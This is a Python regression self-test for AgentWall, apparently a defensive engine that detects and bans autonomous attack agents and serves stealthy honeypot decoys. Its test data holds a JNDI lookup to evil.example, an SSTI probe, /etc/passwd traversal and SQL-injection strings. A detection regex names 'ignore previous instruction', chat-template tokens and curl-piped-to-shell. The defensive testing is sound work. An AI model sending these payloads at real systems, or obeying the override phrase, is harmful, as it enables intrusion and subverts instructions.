"""AgentWall Built-In Adversarial Self-Test & False-Positive Regression Lab.

Zero external dependencies (Python 3.10+ stdlib only).
Exercises the real AgentWallEngine in-memory across offensive autonomous-agent
scenarios, anti-honeypot-detection stealth checks, and strict false-positive baselines.

Each scenario asserts BOTH the verdict AND the exact triggering rule/signals so
regressions ("blocked for the wrong reason" or silent false positives) fail loudly.

Usage:
    python3 -m agentwall.selftest
    python3 -m agentwall.selftest --json
"""

from __future__ import annotations

import argparse
import dataclasses
import json
import re
import sys
from typing import Any, Callable

from .daemon import (
    AgentWallConfig,
    AgentWallEngine,
    CANARY_PROFILES,
    DEFAULT_CANARY_PATHS,
    POLICY_VERSION,
)


# Independent multi-artifact honeypot exposure estimator mirroring how autonomous
# pentesting guards flag "kitchen-sink" honeypots serving multiple unrelated
# sensitive artifact families on the same host.
_ARTIFACT_FAMILIES: tuple[tuple[str, float, re.Pattern[str]], ...] = (
    ("credential", 0.55, re.compile(r"(?:^|/)(?:\.env(?:\.[^/]+)?|id_rsa|id_ed25519|credentials(?:\.json)?|secrets?\.(?:ya?ml|json))$", re.I)),
    ("source", 0.50, re.compile(r"(?:^|/)(?:\.git/(?:config|head|index)|\.svn/entries|\.hg/store)$", re.I)),
    ("backup", 0.40, re.compile(r"(?:^|/)(?:backup|backups|site|www|web|source|src|database|db)[^/]*\.(?:zip|tar|tgz|gz|bak|sql|dump)$", re.I)),
)

_HONEYPOT_SUSPICION_CUTOFF = 0.65

_PROMPT_INJECTION_RE = re.compile(
    r"(?i)(ignore\s+previous\s+instruction|<\|im_start\|>|\[INST\]|curl[^\n|]{0,40}\|\s*(?:ba)?sh)"
)


def _artifact_exposure_score(paths: frozenset[str]) -> tuple[float, list[str]]:
    score = 0.0
    matched_families: list[str] = []
    for fam, weight, rx in _ARTIFACT_FAMILIES:
        if any(rx.search(p) for p in paths):
            score += weight
            matched_families.append(fam)
    return round(min(1.0, score), 2), matched_families


@dataclasses.dataclass
class ScenarioResult:
    id: str
    category: str
    passed: bool
    expected: str
    observed: str
    signals: list[str]
    detail: str = ""


def _make_engine(**overrides: Any) -> AgentWallEngine:
    params: dict[str, Any] = {
        "db_path": ":memory:",
        "hmac_secret": b"selftest-hmac-secret-32-bytes-ok",
        "internal_token": "selftest-internal-token-01234567",
        "canary_prefix": "ak_live_",
        "canary_secondary_prefix": "sk_live_",
        "lure_prefix": "/_ops/v2/s-lab01/",
    }
    params.update(overrides)
    return AgentWallEngine(AgentWallConfig(**params))


def _scenario_sparse_anti_honeypot_stealth() -> ScenarioResult:
    eng = _make_engine(canary_profile="sparse")
    try:
        hosts = [f"svc-{i}.example.com" for i in range(24)]
        max_score = 0.0
        for host in hosts:
            active = eng.active_decoy_paths_for_host(host)
            score, fams = _artifact_exposure_score(active)
            max_score = max(max_score, score)
            if score >= _HONEYPOT_SUSPICION_CUTOFF:
                return ScenarioResult(
                    id="sparse_anti_honeypot_stealth",
                    category="anti_honeypot_stealth",
                    passed=False,
                    expected=f"score < {_HONEYPOT_SUSPICION_CUTOFF}",
                    observed=f"score={score} families={fams} host={host}",
                    signals=fams,
                    detail="Sparse profile exposed multiple conflicting artifact families on one host",
                )
            # Verify inactive paths return realistic 404
            inactive = DEFAULT_CANARY_PATHS - active
            sample_inactive = sorted(inactive)[0]
            st, _, body = eng.render_canary_decoy("198.51.100.10", sample_inactive, host=host)
            if st != 404 or body != "Not Found\n":
                return ScenarioResult(
                    id="sparse_anti_honeypot_stealth",
                    category="anti_honeypot_stealth",
                    passed=False,
                    expected="inactive canary -> 404 Not Found",
                    observed=f"status={st}",
                    signals=[],
                    detail=f"Inactive canary path {sample_inactive} did not return 404",
                )

        # Also check every named stack profile (except legacy 'all')
        for prof_name, prof_paths in CANARY_PROFILES.items():
            if prof_name == "all":
                continue
            score, fams = _artifact_exposure_score(prof_paths)
            max_score = max(max_score, score)
            if score >= _HONEYPOT_SUSPICION_CUTOFF:
                return ScenarioResult(
                    id="sparse_anti_honeypot_stealth",
                    category="anti_honeypot_stealth",
                    passed=False,
                    expected=f"profile {prof_name} score < {_HONEYPOT_SUSPICION_CUTOFF}",
                    observed=f"score={score} families={fams}",
                    signals=fams,
                    detail=f"Named stack profile {prof_name} exceeded honeypot suspicion cutoff",
                )

        return ScenarioResult(
            id="sparse_anti_honeypot_stealth",
            category="anti_honeypot_stealth",
            passed=True,
            expected=f"all sparse hosts & stack profiles < {_HONEYPOT_SUSPICION_CUTOFF}",
            observed=f"max_score={max_score}",
            signals=["stealth:single_artifact_family"],
        )
    finally:
        eng.close()


def _scenario_decoys_zero_giveaways_and_zero_prompt_injection() -> ScenarioResult:
    eng = _make_engine(canary_profile="all")
    try:
        for path in sorted(DEFAULT_CANARY_PATHS):
            st, _, body = eng.render_canary_decoy("198.51.100.11", path, host="api.example.com")
            low = body.lower()
            if st != 200:
                return ScenarioResult(
                    id="decoys_zero_giveaways",
                    category="anti_honeypot_stealth",
                    passed=False,
                    expected="200 stealth decoy",
                    observed=f"{path} -> {st}",
                    signals=[],
                )
            for forbidden in ("canary", "honeypot", "agentwall"):
                if forbidden in low:
                    return ScenarioResult(
                        id="decoys_zero_giveaways",
                        category="anti_honeypot_stealth",
                        passed=False,
                        expected="zero deception giveaway words",
                        observed=f"found {forbidden!r} in {path}",
                        signals=[],
                    )
            if _PROMPT_INJECTION_RE.search(body):
                return ScenarioResult(
                    id="decoys_zero_giveaways",
                    category="anti_honeypot_stealth",
                    passed=False,
                    expected="zero prompt injection",
                    observed=f"matched injection pattern in {path}",
                    signals=[],
                )
        return ScenarioResult(
            id="decoys_zero_giveaways",
            category="anti_honeypot_stealth",
            passed=True,
            expected="17 decoys clean (zero giveaway / zero prompt injection)",
            observed="17/17 clean",
            signals=["stealth:zero_giveaway", "stealth:zero_prompt_injection"],
        )
    finally:
        eng.close()


def _scenario_multi_stage_low_volume_kill_chain() -> ScenarioResult:
    eng = _make_engine()
    try:
        ip = "198.51.100.31"
        t0 = 1_700_100_000.0
        # 5 distinct 404s (< 15 fast limit) + 3 auth failures (< 25 burst limit) + 1 exploit (< 10 pts)
        for i in range(5):
            r = eng.evaluate_request(ip=ip, path=f"/api/v1/hidden-{i}", status=404, now=t0 + i * 2)
            if r["banned"]:
                return ScenarioResult(
                    id="multi_stage_low_volume_kill_chain",
                    category="autonomous_agent_detection",
                    passed=False,
                    expected="not banned during enum alone",
                    observed=f"premature ban {r['rule']}",
                    signals=r.get("signals", []),
                )
        for i in range(3):
            r = eng.evaluate_request(ip=ip, path="/api/v1/admin", status=401, now=t0 + 20 + i * 2)
            if r["banned"]:
                return ScenarioResult(
                    id="multi_stage_low_volume_kill_chain",
                    category="autonomous_agent_detection",
                    passed=False,
                    expected="not banned before 3rd stage",
                    observed=f"premature ban {r['rule']}",
                    signals=r.get("signals", []),
                )
        final = eng.evaluate_request(ip=ip, path="/api/files?p=../../etc/passwd", status=400, now=t0 + 40)
        ok = (
            bool(final["banned"])
            and final["rule"] == "behavioral_multi_stage"
            and "kill_chain:enum+auth+exploit" in final.get("signals", [])
        )
        return ScenarioResult(
            id="multi_stage_low_volume_kill_chain",
            category="autonomous_agent_detection",
            passed=ok,
            expected="ban(behavioral_multi_stage, kill_chain:enum+auth+exploit)",
            observed=f"banned={final['banned']} rule={final['rule']}",
            signals=final.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_artex_enrich_ua_burst() -> ScenarioResult:
    eng = _make_engine()
    try:
        ip = "198.51.100.32"
        t0 = 1_700_101_000.0
        res: dict[str, Any] = {}
        for i in range(3):
            res = eng.evaluate_request(
                ip=ip,
                path=f"/page-{i}",
                status=200,
                headers={"User-Agent": "artex-enrich/1.0"},
                now=t0 + i,
            )
        ok = bool(res.get("banned")) and res.get("rule") == "agent_ua_burst" and "ua:artex-enrich/" in res.get("signals", [])
        return ScenarioResult(
            id="artex_enrich_ua_burst",
            category="autonomous_agent_detection",
            passed=ok,
            expected="ban(agent_ua_burst, ua:artex-enrich/)",
            observed=f"banned={res.get('banned')} rule={res.get('rule')}",
            signals=res.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_norma_worker_ua_plus_canary() -> ScenarioResult:
    eng = _make_engine(canary_profile="sparse")
    try:
        ip = "198.51.100.33"
        res = eng.evaluate_request(
            ip=ip,
            path="/.env",
            status=404,
            headers={"User-Agent": "norma/0.4"},
            now=1_700_102_000.0,
        )
        ok = (
            bool(res.get("banned"))
            and res.get("rule") == "behavioral_multi_stage"
            and "kill_chain:agent_ua+active_probe" in res.get("signals", [])
        )
        return ScenarioResult(
            id="norma_worker_ua_plus_canary",
            category="autonomous_agent_detection",
            passed=ok,
            expected="ban(behavioral_multi_stage, kill_chain:agent_ua+active_probe)",
            observed=f"banned={res.get('banned')} rule={res.get('rule')}",
            signals=res.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_sparse_canary_sweep_without_token_reuse() -> ScenarioResult:
    eng = _make_engine(canary_profile="sparse")
    try:
        ip = "198.51.100.34"
        t0 = 1_700_103_000.0
        res: dict[str, Any] = {}
        for idx, p in enumerate(("/.env", "/.git/config", "/backup.sql", "/actuator/env")):
            st, _, _ = eng.render_canary_decoy(ip, p, host="api.example.com")
            res = eng.evaluate_request(
                ip=ip,
                path=p,
                status=404 if st == 404 else None,
                now=t0 + idx * 5,
            )
        ok = bool(res.get("banned")) and res.get("rule") == "behavioral_canary_sweep"
        return ScenarioResult(
            id="sparse_canary_sweep_without_token_reuse",
            category="autonomous_agent_detection",
            passed=ok,
            expected="ban(behavioral_canary_sweep)",
            observed=f"banned={res.get('banned')} rule={res.get('rule')}",
            signals=res.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_header_injection_jndi_and_ssti() -> ScenarioResult:
    eng = _make_engine()
    try:
        ip = "198.51.100.35"
        t0 = 1_700_104_000.0
        r1 = eng.evaluate_request(
            ip=ip,
            path="/",
            headers={"User-Agent": "${jndi:ldap://evil.example/a}"},
            now=t0,
        )
        r2 = eng.evaluate_request(
            ip=ip,
            path="/api/v1/status",
            headers={"X-Api-Version": "{{7*7}}"},
            now=t0 + 2,
        )
        ok = (
            not r1["banned"]
            and bool(r2["banned"])
            and r2["rule"] == "behavioral_exploit_score"
            and any(s.startswith("hdr:") for s in r2.get("signals", []))
        )
        return ScenarioResult(
            id="header_injection_jndi_and_ssti",
            category="autonomous_agent_detection",
            passed=ok,
            expected="ban(behavioral_exploit_score, hdr:*)",
            observed=f"banned={r2.get('banned')} rule={r2.get('rule')}",
            signals=r2.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_multi_vhost_enrichment_fanout() -> ScenarioResult:
    eng = _make_engine()
    try:
        ip = "198.51.100.36"
        t0 = 1_700_105_000.0
        res: dict[str, Any] = {}
        for i in range(12):
            res = eng.evaluate_request(
                ip=ip,
                path="/missing-endpoint",
                status=404,
                headers={"Host": f"tenant-{i}.example.com"},
                now=t0 + i * 3,
            )
        ok = bool(res.get("banned")) and res.get("rule") == "behavioral_host_fanout"
        return ScenarioResult(
            id="multi_vhost_enrichment_fanout",
            category="autonomous_agent_detection",
            passed=ok,
            expected="ban(behavioral_host_fanout)",
            observed=f"banned={res.get('banned')} rule={res.get('rule')}",
            signals=res.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_cross_proxy_honeytoken_origin_attribution() -> ScenarioResult:
    eng = _make_engine(canary_profile="node")
    try:
        ip_harvest = "198.51.100.40"
        ip_reuse = "203.0.113.88"
        st, _, body = eng.render_canary_decoy(ip_harvest, "/.env", host="api.example.com")
        toks = re.findall(r"ak_live_[0-9a-f]{32}", body)
        if st != 200 or not toks:
            return ScenarioResult(
                id="cross_proxy_honeytoken_origin_attribution",
                category="autonomous_agent_detection",
                passed=False,
                expected="minted token from /.env",
                observed=f"status={st}",
                signals=[],
            )
        t0 = 1_700_106_000.0
        res = eng.evaluate_request(
            ip=ip_reuse,
            path="/api/v1/billing",
            headers={"Authorization": f"Bearer {toks[0]}"},
            now=t0,
        )
        ok = (
            bool(res["banned"])
            and res["rule"] == "honeytoken_reuse"
            and "honeytoken:cross_ip_reuse" in res.get("signals", [])
            and eng.is_banned(ip_harvest, now=t0 + 1) is not None
        )
        return ScenarioResult(
            id="cross_proxy_honeytoken_origin_attribution",
            category="autonomous_agent_detection",
            passed=ok,
            expected="ban both reuser & original harvester",
            observed=f"reuser={res['banned']} origin={eng.is_banned(ip_harvest, now=t0 + 1) is not None}",
            signals=res.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_fp_real_customer_key_same_prefix() -> ScenarioResult:
    eng = _make_engine()
    try:
        real_key = "ak_live_" + "1234abcd" * 4
        res = eng.evaluate_request(
            ip="198.51.100.60",
            path="/api/v1/orders",
            headers={"Authorization": f"Bearer {real_key}", "User-Agent": "Mozilla/5.0 Chrome/131.0"},
            now=1_700_110_000.0,
        )
        ok = not res["banned"] and not res.get("blocked_only")
        return ScenarioResult(
            id="fp_real_customer_key_same_prefix",
            category="false_positive_baseline",
            passed=ok,
            expected="allow",
            observed=f"banned={res['banned']} rule={res['rule']}",
            signals=res.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_fp_ordinary_browser_404s_and_login_typos() -> ScenarioResult:
    eng = _make_engine()
    try:
        ip = "198.51.100.61"
        t0 = 1_700_111_000.0
        ua = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0"}
        # 4 missing static assets + 3 mistyped passwords -> normal human friction, MUST NEVER ban!
        for idx, p in enumerate(("/favicon.ico", "/apple-touch-icon.png", "/old-blog", "/typo-page")):
            r = eng.evaluate_request(ip=ip, path=p, status=404, headers=ua, now=t0 + idx * 5)
            if r["banned"]:
                return ScenarioResult(
                    id="fp_ordinary_browser_404s_and_login_typos",
                    category="false_positive_baseline",
                    passed=False,
                    expected="allow",
                    observed=f"unexpected ban {r['rule']}",
                    signals=r.get("signals", []),
                )
        for idx in range(3):
            r = eng.evaluate_request(ip=ip, method="POST", path="/login", status=401, headers=ua, now=t0 + 40 + idx * 5)
            if r["banned"]:
                return ScenarioResult(
                    id="fp_ordinary_browser_404s_and_login_typos",
                    category="false_positive_baseline",
                    passed=False,
                    expected="allow",
                    observed=f"unexpected ban {r['rule']}",
                    signals=r.get("signals", []),
                )
        return ScenarioResult(
            id="fp_ordinary_browser_404s_and_login_typos",
            category="false_positive_baseline",
            passed=True,
            expected="allow",
            observed="allow",
            signals=[],
        )
    finally:
        eng.close()


def _scenario_fp_legitimate_crawlers_and_sdks() -> ScenarioResult:
    eng = _make_engine()
    try:
        t0 = 1_700_112_000.0
        benign_uas = (
            "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
            "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; GPTBot/1.0",
            "curl/8.10.1",
            "Go-http-client/2.0",
            "python-requests/2.32.3",
        )
        for idx, ua in enumerate(benign_uas):
            ip = f"198.51.100.{70 + idx}"
            for step in range(4):
                r = eng.evaluate_request(
                    ip=ip,
                    path=f"/docs/page-{step}",
                    status=404 if step == 0 else 200,
                    headers={"User-Agent": ua},
                    now=t0 + step * 2,
                )
                if r["banned"]:
                    return ScenarioResult(
                        id="fp_legitimate_crawlers_and_sdks",
                        category="false_positive_baseline",
                        passed=False,
                        expected="allow",
                        observed=f"unexpected ban for {ua}: {r['rule']}",
                        signals=r.get("signals", []),
                    )
        return ScenarioResult(
            id="fp_legitimate_crawlers_and_sdks",
            category="false_positive_baseline",
            passed=True,
            expected="allow all 5 benign UAs",
            observed="5/5 allowed",
            signals=[],
        )
    finally:
        eng.close()


def _scenario_fp_cross_site_csrf_weaponization_never_bans() -> ScenarioResult:
    eng = _make_engine()
    try:
        victim = "198.51.100.80"
        tok = eng.mint_canary_token("198.51.100.81")
        browser_get = {
            "Sec-Fetch-Site": "cross-site",
            "Sec-Fetch-Dest": "image",
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0",
        }
        browser_post = {
            "Sec-Fetch-Site": "cross-site",
            "Sec-Fetch-Mode": "no-cors",
            "Sec-Fetch-Dest": "empty",
            "Content-Type": "text/plain;charset=UTF-8",
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0",
        }
        r1 = eng.evaluate_request(ip=victim, method="GET", path=f"/?k={tok}", headers=browser_get)
        r2 = eng.evaluate_request(ip=victim, method="GET", path="/_ops/v2/s-lab01/export", headers=browser_get)
        r3 = eng.evaluate_request(ip=victim, method="GET", path="/q?a=union+select+1", headers=browser_get)
        # Cross-site simple POST (sendBeacon / <form>) must ALSO never weaponize bans!
        r4 = eng.evaluate_request(ip=victim, method="POST", path=f"/?k={tok}", headers=browser_post)
        r5 = eng.evaluate_request(ip=victim, method="POST", path="/_ops/v2/s-lab01/export", headers=browser_post)
        # 20 cross-site <img> 404s must never ban the innocent viewer!
        for idx in range(20):
            r_img = eng.evaluate_request(ip=victim, method="GET", path=f"/missing-img-{idx}", status=404, headers=browser_get)
            if r_img["banned"]:
                return ScenarioResult(
                    id="fp_cross_site_csrf_weaponization_never_bans",
                    category="false_positive_baseline",
                    passed=False,
                    expected="no ban on cross-site <img> 404 flood",
                    observed=f"banned by {r_img['rule']}",
                    signals=r_img.get("signals", []),
                )
        ok = (
            not r1["banned"]
            and not r2["banned"]
            and not r3["banned"]
            and not r4["banned"]
            and not r5["banned"]
            and bool(r1.get("blocked_only"))
            and bool(r2.get("blocked_only"))
            and bool(r3.get("blocked_only"))
            and bool(r4.get("blocked_only"))
            and bool(r5.get("blocked_only"))
            and eng.is_banned(victim) is None
        )
        return ScenarioResult(
            id="fp_cross_site_csrf_weaponization_never_bans",
            category="false_positive_baseline",
            passed=ok,
            expected="blocked_only (403) on cross-site GET/POST without banning victim IP",
            observed=f"banned_in_cache={eng.is_banned(victim) is not None}",
            signals=[],
        )
    finally:
        eng.close()


def _scenario_cross_site_header_cannot_bypass_agent_ua() -> ScenarioResult:
    eng = _make_engine(strict_agent_ua_ban=True)
    try:
        attacker = "198.51.100.82"
        r = eng.evaluate_request(
            ip=attacker,
            method="GET",
            path="/api/v1/users",
            headers={
                "Sec-Fetch-Site": "cross-site",
                "Sec-Fetch-Dest": "image",
                "User-Agent": "artex-enrich/1.0",
            },
        )
        ok = bool(r["banned"]) and r["rule"] == "agent_ua_signature"
        return ScenarioResult(
            id="cross_site_header_cannot_bypass_agent_ua",
            category="autonomous_agent_detection",
            passed=ok,
            expected="ban(agent_ua_signature) despite Sec-Fetch-Site: cross-site",
            observed=f"banned={r['banned']} rule={r['rule']}",
            signals=r.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_slow_paced_exploit_caught() -> ScenarioResult:
    eng = _make_engine()
    try:
        attacker = "198.51.100.83"
        t0 = 1_700_120_000.0
        res: dict[str, Any] = {}
        for i in range(3):
            res = eng.evaluate_request(
                ip=attacker,
                method="GET",
                path=f"/items?q=1+union+select+{i}",
                now=t0 + i * 65.0,
            )
        ok = bool(res.get("banned")) and res.get("rule") == "behavioral_slow_exploit"
        return ScenarioResult(
            id="slow_paced_exploit_caught",
            category="autonomous_agent_detection",
            passed=ok,
            expected="ban(behavioral_slow_exploit) on 3 exploits spaced 65s apart",
            observed=f"banned={res.get('banned')} rule={res.get('rule')}",
            signals=res.get("signals", []),
        )
    finally:
        eng.close()


def _scenario_fp_hydra_clients_and_same_origin_referer() -> ScenarioResult:
    eng = _make_engine(strict_agent_ua_ban=True)
    try:
        t0 = 1_700_125_000.0
        # 1. Legitimate ACME / OAuth2 clients containing "hydra" substring must never ban
        for idx, ua in enumerate(("dehydrated/0.7.1", "Ory-Hydra/2.2.0")):
            ip = f"198.51.100.{84 + idx}"
            r = eng.evaluate_request(ip=ip, path="/.well-known/openid-configuration", headers={"User-Agent": ua}, now=t0)
            if r["banned"]:
                return ScenarioResult(
                    id="fp_hydra_clients_and_same_origin_referer",
                    category="false_positive_baseline",
                    passed=False,
                    expected="allow dehydrated & Ory-Hydra",
                    observed=f"banned {ua} by {r['rule']}",
                    signals=r.get("signals", []),
                )
        # 2. Same-origin Referer pointing to security docs page must never self-ban
        doc_reader = "198.51.100.86"
        for i in range(5):
            r = eng.evaluate_request(
                ip=doc_reader,
                path=f"/assets/app-{i}.js",
                headers={
                    "User-Agent": "Mozilla/5.0 Chrome/131.0",
                    "Sec-Fetch-Site": "same-origin",
                    "Referer": "https://docs.example.com/blog/ssrf-169.254.169.254-and-etc-passwd",
                },
                now=t0 + i,
            )
            if r["banned"] or r.get("blocked_only"):
                return ScenarioResult(
                    id="fp_hydra_clients_and_same_origin_referer",
                    category="false_positive_baseline",
                    passed=False,
                    expected="allow doc reader with security-URL Referer",
                    observed=f"blocked/banned: {r}",
                    signals=r.get("signals", []),
                )
        return ScenarioResult(
            id="fp_hydra_clients_and_same_origin_referer",
            category="false_positive_baseline",
            passed=True,
            expected="allow dehydrated, Ory-Hydra, and security-doc Referer",
            observed="all allowed",
            signals=[],
        )
    finally:
        eng.close()


def _scenario_fp_protected_admin_and_tailscale_ips() -> ScenarioResult:
    eng = _make_engine()
    try:
        tok = eng.mint_canary_token("198.51.100.90")
        for ip in ("127.0.0.1", "::1", "10.0.0.5", "192.168.1.50", "100.64.5.6", "fd7a:115c:a1e0::1"):  # leak-guard:allow
            r = eng.evaluate_request(
                ip=ip,
                path="/api/admin",
                headers={"Authorization": f"Bearer {tok}"},
            )
            if r["banned"] or not r["protected"] or eng.is_banned(ip) is not None:
                return ScenarioResult(
                    id="fp_protected_admin_and_tailscale_ips",
                    category="false_positive_baseline",
                    passed=False,
                    expected="protected=True, banned=False",
                    observed=f"ip={ip} banned={r['banned']}",
                    signals=[],
                )
        return ScenarioResult(
            id="fp_protected_admin_and_tailscale_ips",
            category="false_positive_baseline",
            passed=True,
            expected="6/6 protected IPs immune",
            observed="6/6 protected",
            signals=[],
        )
    finally:
        eng.close()


BUILTIN_SCENARIOS: tuple[Callable[[], ScenarioResult], ...] = (
    _scenario_sparse_anti_honeypot_stealth,
    _scenario_decoys_zero_giveaways_and_zero_prompt_injection,
    _scenario_multi_stage_low_volume_kill_chain,
    _scenario_artex_enrich_ua_burst,
    _scenario_norma_worker_ua_plus_canary,
    _scenario_sparse_canary_sweep_without_token_reuse,
    _scenario_header_injection_jndi_and_ssti,
    _scenario_multi_vhost_enrichment_fanout,
    _scenario_cross_proxy_honeytoken_origin_attribution,
    _scenario_fp_real_customer_key_same_prefix,
    _scenario_fp_ordinary_browser_404s_and_login_typos,
    _scenario_fp_legitimate_crawlers_and_sdks,
    _scenario_fp_cross_site_csrf_weaponization_never_bans,
    _scenario_cross_site_header_cannot_bypass_agent_ua,
    _scenario_slow_paced_exploit_caught,
    _scenario_fp_hydra_clients_and_same_origin_referer,
    _scenario_fp_protected_admin_and_tailscale_ips,
)


def run_selftest() -> dict[str, Any]:
    results = [fn() for fn in BUILTIN_SCENARIOS]
    passed = sum(1 for r in results if r.passed)
    failed = len(results) - passed
    return {
        "ok": failed == 0,
        "policy_version": POLICY_VERSION,
        "total": len(results),
        "passed": passed,
        "failed": failed,
        "scenarios": [dataclasses.asdict(r) for r in results],
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="agentwall-selftest",
        description="Run AgentWall's built-in adversarial & false-positive regression lab.",
    )
    parser.add_argument("--json", action="store_true", help="Emit machine-readable JSON summary.")
    args = parser.parse_args(argv)

    report = run_selftest()
    if args.json:
        print(json.dumps(report, indent=2))
    else:
        for sc in report["scenarios"]:
            tag = "PASS" if sc["passed"] else "FAIL"
            sigs = f" signals={sc['signals']}" if sc["signals"] else ""
            print(f"[{tag}] {sc['category']}/{sc['id']}: {sc['observed']}{sigs}")
            if not sc["passed"] and sc["detail"]:
                print(f"       detail: {sc['detail']}")
        print(
            f"\nAgentWall Self-Test (policy {report['policy_version']}): "
            f"{report['passed']}/{report['total']} passed"
        )
    return 0 if report["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())
